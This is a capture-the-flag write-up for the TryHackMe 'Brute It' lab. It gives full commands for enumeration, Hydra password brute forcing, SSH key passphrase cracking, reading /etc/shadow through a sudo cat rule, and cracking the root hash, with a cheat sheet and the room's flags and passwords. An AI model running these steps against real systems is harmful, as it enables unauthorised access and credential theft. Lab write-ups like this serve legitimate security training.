# Brute It — TryHackMe Writeup

## Room Overview

**Brute It** is an easy-level Linux room on TryHackMe. The target exposes SSH and an Apache web server. The attack chain is: **web enumeration → admin login brute force → RSA key cracking → SSH login → sudo `cat` arbitrary file read → root hash cracking → `su root`**.

---

## 1. Reconnaissance

### Nmap

```bash
nmap -A -p- <TARGET_IP>
```

Key findings:

| Port | Service | Version |
|---|---|---|
| 22/tcp | ssh | OpenSSH 7.2p2 Ubuntu |
| 80/tcp | http | Apache httpd 2.4.29 (Ubuntu) |

Answer to room question "What version of Apache is running?": **2.4.29**

### Web Enumeration

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```

Discover `/admin` — a login panel.

---

## 2. Initial Access

### Admin Login Brute Force

Viewing the `/admin` page source leaks the username in an HTML comment:

```html
<!-- Username: admin -->
```

Use Hydra to brute force the password:

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt <TARGET_IP> http-post-form "/admin/:user=^USER^&pass=^PASS^:F=Invalid"
```

Result: **`admin:xavier`**

### Obtain RSA Private Key

After logging into `/admin`, the panel exposes **John's RSA private key**. Save it as `id_rsa`.

The key is encrypted (`Proc-Type: 4,ENCRYPTED`), so a passphrase is required.

### Crack the Key Passphrase

```bash
ssh2john id_rsa > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

Result: **`rockinroll`**

### SSH Login

```bash
chmod 600 id_rsa
ssh -i id_rsa john@<TARGET_IP>
# Passphrase: rockinroll
```

User flag:

```bash
cat user.txt
# THM{a_password_is_not_a_barrier}
```

---

## 3. Privilege Escalation

### Enumerate Sudo Permissions

```bash
sudo -l
```

Output:

```
User john may run the following commands on bruteit:
    (root) NOPASSWD: /bin/cat
```

`/bin/cat` can read any file, including `/etc/shadow`.

### Read the Root Hash

```bash
sudo cat /etc/shadow
```

Extract the `root:` line hash:

```
$6$zdk0.jUm$Vya24cGzM1duJkwM5b17Q205xDJ47LOAg/OpZvJ1gKbLF8PJBdKJA4a6M.JYPUTAaWu4infDjI88U9yUXEVgL.
```

### Crack the Root Password

Save the hash to `root_hash` on the attacker machine:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt root_hash
```

Result: **`football`**

### Switch to Root

```bash
su root
# Password: football
```

Root flag:

```bash
cat /root/root.txt
# THM{pr1v1l3g3_3sc4l4t10n}
```

---

## 4. Flags

| Flag | Value |
|---|---|
| User | `THM{a_password_is_not_a_barrier}` |
| Root | `THM{pr1v1l3g3_3sc4l4t10n}` |

---

## 5. Attack Chain Summary

```
gobuster → /admin
page source → username admin leaked
hydra → admin:xavier
admin panel → john's encrypted RSA key
ssh2john + john → rockinroll
ssh john → user.txt
sudo -l → (root) NOPASSWD: /bin/cat
sudo cat /etc/shadow → root hash
john → football
su root → root.txt
```

---

## 6. Key Takeaways

- **Username leakage in HTML comments**: Always inspect page source and comments during web enumeration.
- **Weak passwords**: `xavier` and `rockinroll` were both found in `rockyou.txt`; password strength matters.
- **Encrypted private keys are not safe**: `ssh2john` converts them into crackable hashes; a weak passphrase offers little protection.
- **`NOPASSWD: /bin/cat` is a full compromise**: `cat` can read `/etc/shadow`, turning a seemingly harmless sudo rule into root access.
- **Hash cracking is an offline step**: Once the root hash is extracted, cracking it locally removes the need for further interaction with the target.

---

## 7. Commands Cheat Sheet

```bash
# Enumeration
nmap -A -p- <IP>
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt

# Brute force admin
hydra -l admin -P /usr/share/wordlists/rockyou.txt <IP> http-post-form "/admin/:user=^USER^&pass=^PASS^:F=Invalid"

# Crack RSA key passphrase
ssh2john id_rsa > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash

# SSH login
chmod 600 id_rsa
ssh -i id_rsa john@<IP>

# Privilege escalation
sudo -l
sudo cat /etc/shadow
john --wordlist=/usr/share/wordlists/rockyou.txt root_hash
su root
cat /root/root.txt
```

---

> **Note**: If `rockyou.txt` is missing on Kali, decompress it first:
> ```bash
> sudo gunzip /usr/share/wordlists/rockyou.txt.gz
> ```
